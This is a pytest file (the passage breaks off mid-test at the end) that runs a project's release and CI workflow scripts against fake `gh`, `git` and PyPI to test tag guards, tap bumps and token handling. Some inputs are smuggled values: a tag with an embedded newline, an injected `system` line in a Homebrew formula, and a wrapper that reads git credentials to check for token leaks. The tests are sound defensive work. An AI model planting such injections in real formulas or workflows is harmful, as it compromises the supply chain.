"""Guard the release and CI workflows against the mistakes that break a release.

The workflows are read as text: no YAML parser is a dependency of the project.
The guard scripts they run are extracted and executed for real, so a test goes
red when the guard is removed or loosened, not when a comment changes.
"""

from __future__ import annotations

import json
import os
import re
import subprocess
from fnmatch import fnmatch
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import pytest
import typer.testing
from typer.testing import CliRunner

from qbit_ops.cli.app import app
from tests import conftest
from tests.support import without_comments

REPO_ROOT = Path(__file__).resolve().parent.parent
WORKFLOWS = REPO_ROOT / ".github" / "workflows"
GUARD_STEP = "Require the run to start from the release tag"
REGISTRY = "mcp-registry.yml"
PUBLICATIONS = ("publish.yml", "publish-container.yml", REGISTRY)
DISPATCH_STEP = "Dispatch the registry listing from the tag"
POINT_STEP = "Point the formula at the published sdist"


# A `run:` key opens a step either as its own line or right after the `- `
# that starts the step.
RUN_KEY = re.compile(r"^\s+(- )?run:", re.MULTILINE)


def _read(name: str) -> str:
    return without_comments((WORKFLOWS / name).read_text(encoding="utf-8"))


def _jobs(text: str) -> dict[str, str]:
    """Map each job id of a workflow to its text."""
    body = text.split("\njobs:\n", 1)[1]
    parts = re.split(r"^  ([\w-]+):\n", body, flags=re.MULTILINE)
    return dict(zip(parts[1::2], parts[2::2], strict=True))


def _run_script(job: str, step_name: str) -> str:
    """Return the shell script of the named step of a job."""
    step = job.split(f"- name: {step_name}", 1)[1].split("      - name:", 1)[0]
    lines = step.split("        run: |\n", 1)[1].splitlines()
    body = [line[10:] for line in lines if line.startswith(" " * 10)]
    return "\n".join(body)


def _step_script(workflow: str, step_name: str) -> str:
    """Return the script of the named step, whichever job holds it."""
    holders = [
        job
        for job in _jobs(_read(workflow)).values()
        if f"- name: {step_name}\n" in job
    ]
    assert len(holders) == 1, step_name
    return _run_script(holders[0], step_name)


def _run(script: str, **env: str) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        ["bash", "-c", script],
        env={"PATH": "/usr/bin:/bin", **env},
        capture_output=True,
        text=True,
        check=False,
    )


@pytest.mark.parametrize("name", PUBLICATIONS)
def test_a_publication_refuses_a_run_that_does_not_start_from_the_tag(
    name: str,
) -> None:
    """A run from `main` would make the attestation name the head of `main`."""
    job = next(iter(_jobs(_read(name)).values()))
    script = _run_script(job, GUARD_STEP)

    from_main = _run(script, TAG="v1.2.3", GITHUB_REF="refs/heads/main")
    from_other_tag = _run(script, TAG="v1.2.3", GITHUB_REF="refs/tags/v1.2.4")
    from_tag = _run(script, TAG="v1.2.3", GITHUB_REF="refs/tags/v1.2.3")

    assert from_main.returncode == 1, from_main.stdout
    assert from_other_tag.returncode == 1
    assert from_tag.returncode == 0, from_tag.stdout


@pytest.mark.parametrize(
    ("tag", "ref"),
    [
        ("", "refs/heads/main"),
        ("", "refs/tags/"),
        ("main", "refs/tags/main"),
        ("v1.2", "refs/tags/v1.2"),
        ("v1.2.3-rc1", "refs/tags/v1.2.3-rc1"),
        ("v1.2.3\nmain", "refs/tags/v1.2.3\nmain"),
    ],
)
def test_the_pypi_publication_refuses_a_run_without_a_release_tag(
    tag: str, ref: str
) -> None:
    job = _jobs(_read("publish.yml"))["build"]
    script = _run_script(job, GUARD_STEP)

    assert _run(script, TAG=tag, GITHUB_REF=ref).returncode == 1


@pytest.mark.parametrize("name", PUBLICATIONS)
def test_a_publication_checks_out_the_commit_of_its_run(name: str) -> None:
    """That commit is the one the tag guard checks."""
    checkouts = [
        step.split("      - name:", 1)[0]
        for job in _jobs(_read(name)).values()
        for step in job.split("actions/checkout@")[1:]
    ]
    # A checkout of another repository takes its own main.
    ours = [step for step in checkouts if "repository:" not in step]

    assert ours
    for step in ours:
        assert "\n          ref: ${{ github.sha }}\n" in step, step


# The setup actions that write the GitHub Actions cache unless told not to.
CACHE_SWITCHES = {
    "docker/setup-qemu-action@": "cache-image: false",
    "docker/setup-buildx-action@": "cache-binary: false",
}


def test_a_publication_takes_nothing_from_the_actions_cache() -> None:
    seen = []
    for name in PUBLICATIONS:
        text = _read(name)
        assert "type=gha" not in text, name
        for action, switch in CACHE_SWITCHES.items():
            for step in text.split(f"uses: {action}")[1:]:
                step = step.split("      - name:", 1)[0]
                assert f"\n          {switch}\n" in step, name
                seen.append(action)

    assert sorted(seen) == sorted(CACHE_SWITCHES)


def test_the_package_is_built_by_a_backend_held_to_its_hashes() -> None:
    build = _jobs(_read("publish.yml"))["build"]
    listed = ".github/build-requirements.txt"
    pins = without_comments(
        (REPO_ROOT / listed).read_text(encoding="utf-8")
    ).replace("\\\n", "")

    commands = [
        f"python -m pip install --require-hashes -r {listed}",
        'python -c "from poetry.core.masonry import api; '
        "api.build_sdist('dist'); api.build_wheel('dist')\"",
    ]
    assert (
        re.findall(
            r"^ +(?:run: )?(.*\b(?:install|poetry|pipx|uvx?)\b.*)$", build, re.M
        )
        == commands
    )
    tried = _step_script("ci.yml", "Build the package as a release does")
    assert [line for line in tried.splitlines() if line in commands] == commands
    for line in filter(None, map(str.strip, pins.splitlines())):
        assert re.fullmatch(
            r"[\w.-]+==[\w.]+(?: +--hash=sha256:[a-f0-9]{64})+", line
        ), line
    assert "==" in pins


def test_a_publication_by_hand_skips_the_files_already_on_pypi() -> None:
    job = _jobs(_read("publish.yml"))["publish"]

    assert "\n          skip-existing: true\n" in job


@pytest.mark.parametrize(
    ("statuses", "expected", "attempts"),
    [
        (["0"], 0, 1),
        (["75", "75", "0"], 0, 3),
        (["75"] * 6, 75, 6),
        (["1"], 1, 1),
        (["2"], 2, 1),
        (["75", "1"], 1, 2),
    ],
)
def test_the_tap_bump_retries_only_a_release_pypi_does_not_list_yet(
    tmp_path: Path, statuses: list[str], expected: int, attempts: int
) -> None:
    script = _step_script("publish.yml", POINT_STEP)
    (tmp_path / "statuses").write_text("\n".join(statuses) + "\n")
    _fake(
        tmp_path,
        "python3",
        'echo "$*" >> "$FOLDER/calls"\n'
        'exit "$(sed -n "$(wc -l < "$FOLDER/calls")p" "$FOLDER/statuses")"',
    )
    _fake(tmp_path, "sleep", "exit 0")

    # The runner's default shell: `bash -e {0}`.
    result = _run(
        f"cd '{tmp_path}'\nset -e\n{script}",
        PATH=f"{tmp_path}:/usr/bin:/bin",
        FOLDER=str(tmp_path),
        TAG="v1.2.3",
        GITHUB_OUTPUT=str(tmp_path / "output"),
    )

    assert result.returncode == expected, result.stdout
    calls = (tmp_path / "calls").read_text().splitlines()
    assert len(calls) == attempts
    assert all(call.endswith("--version v1.2.3 --dist dist") for call in calls)


BUILT = (
    "          artifact-ids: ${{ needs.build.outputs.dist }}\n"
    "          path: dist/\n"
)


def test_the_built_files_are_fetched_by_the_id_of_their_upload() -> None:
    """An id names one upload, where a name can be taken again."""
    jobs = _jobs(_read("publish.yml"))

    assert "      dist: ${{ steps.dist.outputs.artifact-id }}\n" in (
        jobs["build"]
    )
    assert "        id: dist\n        uses: actions/upload-artifact@" in (
        jobs["build"]
    )
    for name in ("verify", "publish", "formula"):
        needs = re.search(r"^    needs: (.+)$", jobs[name], re.MULTILINE)
        assert needs and "build" in needs.group(1), name
        assert jobs[name].count(BUILT) == 1, name
        assert "name: dist\n" not in jobs[name], name


def test_the_files_on_pypi_are_compared_before_the_formula_moves() -> None:
    job = _jobs(_read("publish.yml"))["formula"]

    assert job.index(BUILT) < job.index(f"- name: {POINT_STEP}")


# A branch on a commit that does not exist, then a pull request with no head.
PROBES = (
    "api --include -X POST repos/LECOQQ/homebrew-qbit-ops/git/refs "
    f"-f ref=refs/heads/probe/no-such-commit -f sha={'0' * 40}",
    "api --include -X POST repos/LECOQQ/homebrew-qbit-ops/pulls "
    "-f title=probe -f base=main -f head=probe/no-such-branch",
)


@pytest.mark.parametrize(
    ("answers", "expected", "asked"),
    [
        (["422", "422"], 0, 2),
        (["403", "422"], 1, 1),
        (["401", "422"], 1, 1),
        (["422", "403"], 1, 2),
        (["201", "422"], 1, 1),
        (["", "422"], 1, 1),
    ],
)
def test_the_token_probe_needs_both_the_push_and_the_pull_request_right(
    tmp_path: Path, answers: list[str], expected: int, asked: int
) -> None:
    script = _step_script(
        "tap-token.yml",
        "Ask the tap for a branch and a pull request it must refuse",
    )
    (tmp_path / "answers").write_text("\n".join(answers) + "\n")
    _fake(
        tmp_path,
        "gh",
        'echo "$*" >> "$FOLDER/calls"\n'
        'code="$(sed -n "$(wc -l < "$FOLDER/calls")p" "$FOLDER/answers")"\n'
        '[ -z "$code" ] || printf "HTTP/2.0 %s x\\r\\n" "$code"\n'
        "exit 1",
    )

    result = _run(
        f"set -e\n{script}",
        PATH=f"{tmp_path}:/usr/bin:/bin",
        FOLDER=str(tmp_path),
        GH_TOKEN="UNMISTAKABLE-token",
    )

    calls = (tmp_path / "calls").read_text().splitlines()
    assert result.returncode == expected, result.stdout
    assert calls == list(PROBES[:asked])
    assert "UNMISTAKABLE" not in "".join(calls) + result.stdout


PR_STEP = "Open the bump as a pull request, merged once the tap's checks pass"
FAKE_GH = """\
echo "$*" >> "$FOLDER/calls"
case "$1 $2" in
  "pr list")
    # As `gh` answers: the filters asked for, and only the fields asked for.
    state=open base= fields=
    while [ "$#" -gt 0 ]; do
      case "$1" in
        --state) state="$2" ;;
        --base) base="$2" ;;
        --json) fields="$2" ;;
      esac
      shift
    done
    jq --arg state "$state" --arg base "$base" --arg fields "$fields" '
      [ .[]
        | select($state == "all" or .state == $state)
        | select($base == "" or .baseRefName == $base)
        | with_entries(select(
            .key as $key | $fields | split(",") | index($key))) ]
      ' "$FOLDER/prs.json"
    exit "${FAKE_LIST:-0}" ;;
  "pr create") echo "https://github.invalid/tap/pull/50" ;;
  "pr view") echo "${FAKE_ARMED:-false}"; exit "${FAKE_VIEW:-0}" ;;
  "pr merge")
    case " $* " in *" --disable-auto "*) exit "${FAKE_DISARM:-0}" ;; esac ;;
  "pr close")
    [ ! -x "$FOLDER/on-close" ] || "$FOLDER/on-close"
    exit "${FAKE_CLOSE:-0}" ;;
esac"""


def _formula(version: str, sha: str = "0") -> str:
    return (
        "class QbitOps < Formula\n"
        f'  url "https://files.invalid/qbit_ops-{version}.tar.gz"\n'
        f'  sha256 "{sha}"\n'
        '  license "MIT"\n'
        "end\n"
    )


class _Tap:
    """A local tap repository with its remote, and a fake `gh`."""

    def __init__(self, folder: Path) -> None:
        self.folder = folder
        self.remote = folder / "remote.git"
        self.clone = folder / "tap"
        self.env = {
            "PATH": f"{folder}:/usr/bin:/bin",
            "HOME": str(folder),
            "GIT_CONFIG_NOSYSTEM": "1",
            "FOLDER": str(folder),
        }
        _fake(folder, "gh", FAKE_GH)
        self.git(folder, "init", "--bare", "-b", "main", str(self.remote))
        self.git(folder, "clone", str(self.remote), str(self.clone))
        self.push(self.clone, "main", _formula("0.8.0"))

    def git(self, cwd: Path, *args: str) -> str:
        return subprocess.run(
            ["git", "-c", "user.name=t", "-c", "user.email=t@t", *args],
            cwd=cwd,
            env=self.env,
            capture_output=True,
            text=True,
            check=True,
        ).stdout

    def push(self, clone: Path, branch: str, formula: str) -> None:
        (clone / "Formula").mkdir(exist_ok=True)
        (clone / "Formula" / "qbit-ops.rb").write_text(formula)
        self.git(clone, "add", "Formula")
        self.git(clone, "commit", "-m", "x")
        self.git(clone, "push", "origin", f"HEAD:refs/heads/{branch}")

    def merges_on_close(self, version: str) -> None:
        """An older bump lands on `main` while it is being closed."""
        self.lands_on_close(_formula(version, "8"))

    def lands_on_close(self, formula: str) -> None:
        """`main` takes this formula while an older bump is being closed."""
        other = self.folder / "other"
        self.git(self.folder, "clone", str(self.remote), str(other))
        (other / "Formula" / "qbit-ops.rb").write_text(formula)
        self.git(other, "commit", "-am", "older")
        _fake(
            self.folder,
            "on-close",
            f'git -C "{other}" push -q origin HEAD:main 2>/dev/null || true',
        )

    def bump(
        self,
        version: str,
        *prs: tuple[int, str],
        forks: tuple[tuple[int, str], ...] = (),
        closed: tuple[tuple[int, str], ...] = (),
        elsewhere: tuple[tuple[int, str], ...] = (),
        **env: str,
    ) -> subprocess.CompletedProcess[str]:
        listed = [
            {
                "number": number,
                "headRefName": head,
                "isCrossRepository": False,
                "state": "open",
                "baseRefName": "main",
                **changed,
            }
            for changed, group in (
                ({}, prs),
                ({"isCrossRepository": True}, forks),
                ({"state": "closed"}, closed),
                ({"baseRefName": "next"}, elsewhere),
            )
            for number, head in group
        ]
        (self.folder / "prs.json").write_text(json.dumps(listed))
        (self.clone / "Formula" / "qbit-ops.rb").write_text(
            _formula(version, "9")
        )
        return subprocess.run(
            ["bash", "-c", _step_script("publish.yml", PR_STEP)],
            cwd=self.clone,
            env={
                **self.env,
                "TAG": f"v{version}",
                "TAP_REPO": "owner/tap",
                "GH_TOKEN": "UNMISTAKABLE-token",
                **env,
            },
            capture_output=True,
            text=True,
            check=False,
        )

    def branches(self) -> set[str]:
        out = self.git(self.remote, "branch", "--format=%(refname:short)")
        return set(out.split())

    def on_remote(self, branch: str) -> str:
        return self.git(self.remote, "show", f"{branch}:Formula/qbit-ops.rb")

    def calls(self, verb: str) -> list[str]:
        """The arguments of each `gh pr <verb>`."""
        calls = self.folder / "calls"
        lines = calls.read_text().splitlines() if calls.exists() else []
        return [
            line.removeprefix(f"pr {verb} ")
            for line in lines
            if line.startswith(f"pr {verb} ")
        ]

    def acted(self) -> list[str]:
        """Every `gh` call that changes something, as "verb target".

        Withdrawing an arming is "disarm", apart from the merge that sets it.
        """
        lines = (self.folder / "calls").read_text().splitlines()
        words = [line.split() for line in lines if line.startswith("pr ")]
        for word in words:
            if "--disable-auto" in word:
                word[1] = "disarm"
        return [
            word[1] if word[1] == "create" else f"{word[1]} {word[2]}"
            for word in words
            if word[1] in ("create", "close", "merge", "disarm")
        ]


def test_the_tap_bump_opens_one_pull_request_and_arms_it(
    tmp_path: Path,
) -> None:
    tap = _Tap(tmp_path)

    result = tap.bump("0.9.0")

    assert result.returncode == 0, result.stderr
    assert tap.acted() == ["create", "merge 50"]
    assert "--auto --rebase" in tap.calls("merge")[0]
    assert tap.on_remote("bump/qbit-ops-0.9.0") == _formula("0.9.0", "9")
    # Armed for the commit pushed here, and no other head of the branch.
    pushed = tap.git(tap.remote, "rev-parse", "bump/qbit-ops-0.9.0").strip()
    assert tap.calls("merge")[0].endswith(f"--match-head-commit {pushed}")


@pytest.mark.parametrize(
    ("armed", "acted"),
    [("false", ["merge 41"]), ("true", ["disarm 41", "merge 41"])],
)
def test_a_tap_bump_run_again_rebuilds_its_branch_and_opens_nothing(
    tmp_path: Path, armed: str, acted: list[str]
) -> None:
    tap = _Tap(tmp_path)
    earlier = tmp_path / "earlier"
    tap.git(tmp_path, "clone", str(tap.remote), str(earlier))
    tap.push(earlier, "bump/qbit-ops-0.9.0", _formula("0.9.0", "7"))

    result = tap.bump("0.9.0", (41, "bump/qbit-ops-0.9.0"), FAKE_ARMED=armed)

    assert result.returncode == 0, result.stderr
    assert tap.acted() == acted
    assert tap.on_remote("bump/qbit-ops-0.9.0") == _formula("0.9.0", "9")
    pushed = tap.git(tap.remote, "rev-parse", "bump/qbit-ops-0.9.0").strip()
    assert tap.calls("merge")[-1].endswith(f"--match-head-commit {pushed}")


NAMES_NO_RELEASE = "class QbitOps < Formula\nend\n"


@pytest.mark.parametrize(
    "landing",
    [None, _formula("0.8.5", "8"), NAMES_NO_RELEASE],
    ids=["main-stays", "main-moves", "main-unreadable"],
)
@pytest.mark.parametrize(
    ("view_status", "disarm_status", "acted"),
    [("1", "0", []), ("0", "1", ["disarm 41"])],
    ids=["view-fails", "withdrawal-fails"],
)
def test_a_tap_bump_pushes_nothing_until_its_auto_merge_is_withdrawn(
    tmp_path: Path,
    view_status: str,
    disarm_status: str,
    acted: list[str],
    landing: str | None,
) -> None:
    tap = _Tap(tmp_path)
    earlier = tmp_path / "earlier"
    tap.git(tmp_path, "clone", str(tap.remote), str(earlier))
    tap.push(earlier, "bump/qbit-ops-0.9.0", _formula("0.9.0", "7"))
    if landing:
        tap.lands_on_close(landing)

    result = tap.bump(
        "0.9.0",
        (38, "bump/qbit-ops-0.8.1"),
        (41, "bump/qbit-ops-0.9.0"),
        FAKE_ARMED="true",
        FAKE_VIEW=view_status,
        FAKE_DISARM=disarm_status,
    )

    assert result.returncode != 0
    assert tap.on_remote("bump/qbit-ops-0.9.0") == _formula("0.9.0", "7")
    assert tap.acted() == acted
    # The step reports a refused withdrawal; `gh` reports a failed read.
    assert result.stdout.count("::error::") == len(acted)


def test_a_tap_bump_closes_the_older_ones_once_its_own_is_open(
    tmp_path: Path,
) -> None:
    tap = _Tap(tmp_path)

    result = tap.bump(
        "0.10.0",
        (38, "bump/qbit-ops-0.9.0"),
        (39, "bump/qbit-ops-0.8.1"),
    )

    assert result.returncode == 0, result.stderr
    assert tap.acted() == ["create", "close 38", "close 39", "merge 50"]
    assert all("--delete-branch" in call for call in tap.calls("close"))


def test_a_newer_open_bump_is_neither_closed_nor_doubled(
    tmp_path: Path,
) -> None:
    tap = _Tap(tmp_path)

    result = tap.bump(
        "0.9.0",
        (39, "bump/qbit-ops-0.8.1"),
        (40, "bump/qbit-ops-0.10.0"),
    )

    assert result.returncode == 0, result.stderr
    assert tap.acted() == []
    assert tap.branches() == {"main"}


def test_a_tap_bump_never_counts_a_fork_or_another_branch(
    tmp_path: Path,
) -> None:
    tap = _Tap(tmp_path)

    result = tap.bump(
        "0.9.0",
        (2, "feature/anything"),
        (3, "bump/qbit-ops-next"),
        forks=(
            (4, "bump/qbit-ops-999.0.0"),
            (5, "bump/qbit-ops-0.9.0"),
            (6, "bump/qbit-ops-0.1.0"),
        ),
    )

    assert result.returncode == 0, result.stderr
    assert tap.acted() == ["create", "merge 50"]


def test_only_an_open_bump_into_main_supersedes(tmp_path: Path) -> None:
    tap = _Tap(tmp_path)

    result = tap.bump(
        "0.9.0",
        closed=((40, "bump/qbit-ops-0.10.0"),),
        elsewhere=((42, "bump/qbit-ops-0.11.0"),),
    )

    assert result.returncode == 0, result.stderr
    assert tap.acted() == ["create", "merge 50"]


def test_the_tap_is_checked_out_with_its_history() -> None:
    """Telling whether `main` moved since the checkout needs the history."""
    job = _jobs(_read("publish.yml"))["bump-tap"]
    checkout = job.split("- name: Check out the tap", 1)[1]

    assert "\n          fetch-depth: 0\n" in checkout.split("- name:", 1)[0]


def test_a_formula_already_current_only_closes_the_older_bumps(
    tmp_path: Path,
) -> None:
    tap = _Tap(tmp_path)
    tap.push(tap.clone, "main", _formula("0.9.0", "9"))

    result = tap.bump("0.9.0", (38, "bump/qbit-ops-0.8.1"))

    assert result.returncode == 0, result.stderr
    assert tap.acted() == ["close 38"]
    assert tap.branches() == {"main"}


def test_a_tap_bump_run_after_main_took_the_release_opens_nothing(
    tmp_path: Path,
) -> None:
    """The job may be run again long after the formula was written."""
    tap = _Tap(tmp_path)
    later = tmp_path / "later"
    tap.git(tmp_path, "clone", str(tap.remote), str(later))
    tap.push(later, "main", _formula("0.9.0", "9"))

    result = tap.bump("0.9.0", (38, "bump/qbit-ops-0.8.1"))

    assert result.returncode == 0, result.stderr
    assert tap.acted() == ["close 38"]
    assert tap.branches() == {"main"}


@pytest.mark.parametrize(
    ("main", "close_status"), [("0.9.0", 0), ("0.10.0", 0), ("0.9.0", 1)]
)
def test_the_open_bump_to_a_release_main_already_has_is_closed(
    tmp_path: Path, main: str, close_status: int
) -> None:
    tap = _Tap(tmp_path)
    later = tmp_path / "later"
    tap.git(tmp_path, "clone", str(tap.remote), str(later))
    tap.push(later, "main", _formula(main, "9"))

    result = tap.bump(
        "0.9.0", (41, "bump/qbit-ops-0.9.0"), FAKE_CLOSE=str(close_status)
    )

    assert result.returncode == close_status, result.stderr
    assert tap.acted() == ["close 41"]
    assert "--delete-branch" in tap.calls("close")[0]


def test_the_open_bump_stays_when_main_went_back_on_the_release(
    tmp_path: Path,
) -> None:
    """Reverted on `main` after the checkout: nothing to commit, or close."""
    tap = _Tap(tmp_path)
    revert = tmp_path / "revert"
    tap.git(tmp_path, "clone", str(tap.remote), str(revert))
    tap.push(tap.clone, "main", _formula("0.9.0", "9"))
    tap.git(revert, "pull", "-q", "origin", "main")
    tap.push(revert, "main", _formula("0.8.0"))

    result = tap.bump("0.9.0", (41, "bump/qbit-ops-0.9.0"))

    assert result.returncode == 0, result.stderr
    assert tap.acted() == []


def test_a_tap_bump_under_which_main_moved_is_neither_rebased_nor_armed(
    tmp_path: Path,
) -> None:
    tap = _Tap(tmp_path)
    tap.merges_on_close("0.8.5")

    result = tap.bump("0.9.0", (38, "bump/qbit-ops-0.8.5"))

    assert result.returncode == 1, result.stderr
    assert tap.acted() == ["create", "close 38"]
    branch = "bump/qbit-ops-0.9.0"
    assert tap.on_remote(branch) == _formula("0.9.0", "9")
    # Still on the `main` that was judged: nothing was merged into the file.
    before = tap.git(tap.remote, "rev-parse", "main~1")
    assert tap.git(tap.remote, "rev-parse", f"{branch}~1") == before


@pytest.mark.parametrize(
    ("armed", "acted"),
    [("false", ["close 38"]), ("true", ["disarm 41", "close 38"])],
)
def test_a_tap_bump_that_stops_on_a_moved_main_leaves_nothing_armed(
    tmp_path: Path, armed: str, acted: list[str]
) -> None:
    tap = _Tap(tmp_path)
    tap.merges_on_close("0.8.5")

    result = tap.bump(
        "0.9.0",
        (38, "bump/qbit-ops-0.8.5"),
        (41, "bump/qbit-ops-0.9.0"),
        FAKE_ARMED=armed,
    )

    assert result.returncode == 1, result.stderr
    assert tap.acted() == acted
    assert result.stdout.count("::error::") == 1


def test_an_armed_tap_bump_is_disarmed_when_main_cannot_be_read(
    tmp_path: Path,
) -> None:
    tap = _Tap(tmp_path)
    tap.lands_on_close(NAMES_NO_RELEASE)

    result = tap.bump(
        "0.9.0",
        (38, "bump/qbit-ops-0.8.5"),
        (41, "bump/qbit-ops-0.9.0"),
        FAKE_ARMED="true",
    )

    assert result.returncode == 1, result.stderr
    assert tap.acted() == ["disarm 41", "close 38"]


def test_a_formula_on_main_that_names_no_release_stops_the_bump(
    tmp_path: Path,
) -> None:
    tap = _Tap(tmp_path)
    later = tmp_path / "later"
    tap.git(tmp_path, "clone", str(tap.remote), str(later))
    tap.push(later, "main", "class QbitOps < Formula\nend\n")

    result = tap.bump("0.9.0", (41, "bump/qbit-ops-0.9.0"))

    assert result.returncode == 1, result.stderr
    assert tap.acted() == []
    assert tap.branches() == {"main"}


def test_a_tap_bump_behind_main_is_closed_not_armed(tmp_path: Path) -> None:
    tap = _Tap(tmp_path)
    tap.merges_on_close("0.9.1")

    result = tap.bump("0.9.0", (38, "bump/qbit-ops-0.8.5"))

    assert result.returncode == 0, result.stderr
    assert tap.acted() == ["create", "close 38", "close 50"]


def test_an_older_bump_that_cannot_be_closed_fails_the_job_at_the_end(
    tmp_path: Path,
) -> None:
    tap = _Tap(tmp_path)

    result = tap.bump("0.9.0", (38, "bump/qbit-ops-0.8.1"), FAKE_CLOSE="1")

    assert result.returncode == 1, result.stderr
    assert tap.acted() == ["create", "close 38", "merge 50"]


def test_nothing_is_pushed_when_the_open_bumps_cannot_be_read(
    tmp_path: Path,
) -> None:
    tap = _Tap(tmp_path)

    result = tap.bump("0.9.0", FAKE_LIST="1")

    assert result.returncode != 0
    assert tap.acted() == []
    assert tap.branches() == {"main"}


def test_the_tap_token_reaches_git_through_its_environment_only(
    tmp_path: Path,
) -> None:
    tap = _Tap(tmp_path)
    _fake(
        tmp_path,
        "git",
        'echo "$*" >> "$FOLDER/git-argv"\n'
        "# On a push, ask what credentials these very options give.\n"
        'case " $* " in *" push "*)\n'
        "  printf 'protocol=https\\nhost=github.com\\n\\n' |\n"
        '    /usr/bin/git "$1" "$2" "$3" "$4" credential fill '
        '> "$FOLDER/credential" ;;\n'
        "esac\n"
        'exec /usr/bin/git "$@"',
    )

    result = tap.bump("0.9.0", GIT_TERMINAL_PROMPT="0")

    assert result.returncode == 0, result.stderr
    credential = (tmp_path / "credential").read_text().splitlines()
    assert "username=x-access-token" in credential
    assert "password=UNMISTAKABLE-token" in credential
    seen = (tmp_path / "git-argv").read_text() + (
        tmp_path / "calls"
    ).read_text()
    assert "UNMISTAKABLE" not in seen + result.stdout + result.stderr
    assert "UNMISTAKABLE" not in (tap.clone / ".git" / "config").read_text()


def test_the_tap_token_is_given_to_the_step_that_writes_and_no_other() -> None:
    text = (WORKFLOWS / "publish.yml").read_text(encoding="utf-8")
    jobs = _jobs(_read("publish.yml"))
    pr_step = jobs["bump-tap"].split(f"- name: {PR_STEP}", 1)[1]

    assert text.count("secrets.") == 1
    assert "GH_TOKEN: ${{ secrets.HOMEBREW_TAP_TOKEN }}" in pr_step
    assert "zizmor: ignore" not in text
    for name in ("formula", "bump-tap"):
        checkouts = jobs[name].count("actions/checkout@")
        assert checkouts == jobs[name].count("persist-credentials: false")


def test_the_formula_is_written_apart_from_the_token() -> None:
    jobs = _jobs(_read("publish.yml"))
    moved = "if: steps.moved.outputs.changed == 'true'\n"

    assert jobs["formula"].count(moved) == 2
    upload = jobs["formula"].split("- name: Hand the formula over\n", 1)[1]
    upload = upload.split("      - name:", 1)[0]
    assert upload.startswith("        id: formula\n")
    assert "upload-artifact@" in upload
    handed = "\n      formula: ${{ steps.formula.outputs.artifact-id }}\n"
    assert handed in jobs["formula"]
    # Fetched by id: exactly the file that job uploaded.
    fetch = jobs["bump-tap"].split("download-artifact@", 1)[1]
    fetch = fetch.split("      - name:", 1)[0]
    assert "artifact-ids: ${{ needs.formula.outputs.formula }}\n" in fetch
    assert "\n          name:" not in fetch
    # Nothing but that file crosses over: the job holding the token checks the
    # tap out itself, at its own main.
    assert jobs["bump-tap"].count("needs.formula") == 1
    assert "\n          ref: " in jobs["bump-tap"].split("repository:", 1)[0]
    assert "ref:" not in jobs["bump-tap"].split("repository:", 1)[1]


CHECK_STEP = "Refuse a formula that changes more than the release and resources"
# Served to the script in place of PyPI, by every Python the step starts.
FAKE_PYPI = """\
import io, os, urllib.request
urllib.request.urlopen = lambda *a, **k: io.BytesIO(
    open(os.environ["FAKE_LISTING"], "rb").read()
)
"""


@pytest.mark.parametrize(
    ("main", "extra", "passes", "taken"),
    [
        ("0.8.0", "", True, True),
        ("0.8.0", '  system "true"\n', False, False),
        # A tap past the release takes nothing, whatever the file holds.
        ("0.10.0", '  system "true"\n', True, False),
    ],
    ids=["moved", "refused", "tap-newer"],
)
def test_the_job_holding_the_token_takes_only_a_release_and_resources(
    tmp_path: Path, main: str, extra: str, passes: bool, taken: bool
) -> None:
    """The real step, on a formula handed over."""
    url = "https://files.pythonhosted.org/packages/aa/qbit_ops-0.9.0.tar.gz"
    (tmp_path / "listing").write_text(
        json.dumps(
            {
                "urls": [
                    {
                        "packagetype": "sdist",
                        "url": url,
                        "digests": {"sha256": "9" * 64},
                    }
                ]
            }
        )
    )
    (tmp_path / "sitecustomize.py").write_text(FAKE_PYPI)
    (tmp_path / "source").symlink_to(REPO_ROOT)
    formula = tmp_path / "tap" / "Formula" / "qbit-ops.rb"
    formula.parent.mkdir(parents=True)
    base = _formula(main)
    formula.write_text(base)
    rendered = tmp_path / "runner" / "formula" / "qbit-ops.rb"
    rendered.parent.mkdir(parents=True)
    bumped = _formula("0.9.0", "9" * 64).replace(
        "https://files.invalid/qbit_ops-0.9.0.tar.gz", url
    )
    bumped = bumped.replace("end\n", f"{extra}end\n")
    rendered.write_text(bumped)
    job = _jobs(_read("publish.yml"))["bump-tap"]
    names = re.findall(r"- name: (.+)", job)
    assert names.index(CHECK_STEP) < names.index(PR_STEP)
    check = job.split(f"- name: {CHECK_STEP}\n", 1)[1].split("- name:", 1)[0]
    assert not re.search(r"^\s*if:", check, re.MULTILINE)
    # Nothing but the script that judges the file puts it in the tap.
    assert not re.search(r"\b(cp|mv|install) ", job)

    result = _run(
        f"set -e\ncd '{tmp_path}'\n{_run_script(job, CHECK_STEP)}",
        TAG="v0.9.0",
        RUNNER_TEMP=str(tmp_path / "runner"),
        PYTHONPATH=str(tmp_path),
        FAKE_LISTING=str(tmp_path / "listing"),
    )

    assert (result.returncode == 0) is passes, result.stderr
    assert formula.read_text() == (bumped if taken else base)


@pytest.mark.parametrize(
    ("edit", "changed"), [("", "false"), ("# moved\n", "true")]
)
def test_the_resources_are_refreshed_only_for_a_formula_that_moved(
    tmp_path: Path, edit: str, changed: str
) -> None:
    tap = _Tap(tmp_path)
    formula = tap.clone / "Formula" / "qbit-ops.rb"
    formula.write_text(formula.read_text() + edit)

    result = subprocess.run(
        [
            "bash",
            "-c",
            _step_script("publish.yml", "Tell whether the formula moved"),
        ],
        cwd=tmp_path,
        env={**tap.env, "GITHUB_OUTPUT": str(tmp_path / "output")},
        capture_output=True,
        text=True,
        check=False,
    )

    assert result.returncode == 0, result.stderr
    assert (tmp_path / "output").read_text() == f"changed={changed}\n"


TUI_EXTRA = '  pypi_packages package_name: "qbit-ops[tui]"\n'
TUI_EXTRA_WITH_EXCLUSIONS = (
    '  pypi_packages package_name:     "qbit-ops[tui]",\n'
    '                exclude_packages: "pydantic"\n'
)
TEXTUAL = '  resource "textual" do\n'


@pytest.mark.parametrize(
    ("refreshed", "brew_status", "passes"),
    [
        (TUI_EXTRA + TEXTUAL, "0", True),
        (TUI_EXTRA_WITH_EXCLUSIONS + TEXTUAL, "0", True),
        (TUI_EXTRA, "0", False),
        (TUI_EXTRA_WITH_EXCLUSIONS, "0", False),
        (TEXTUAL, "0", False),
        (TUI_EXTRA.replace("[tui]", "") + TEXTUAL, "0", False),
        (
            TUI_EXTRA_WITH_EXCLUSIONS.replace("[tui]", "") + TEXTUAL,
            "0",
            False,
        ),
        (TUI_EXTRA + TEXTUAL, "1", False),
    ],
)
def test_the_refreshed_formula_keeps_the_tui_extra_or_stops_the_bump(
    tmp_path: Path, refreshed: str, brew_status: str, passes: bool
) -> None:
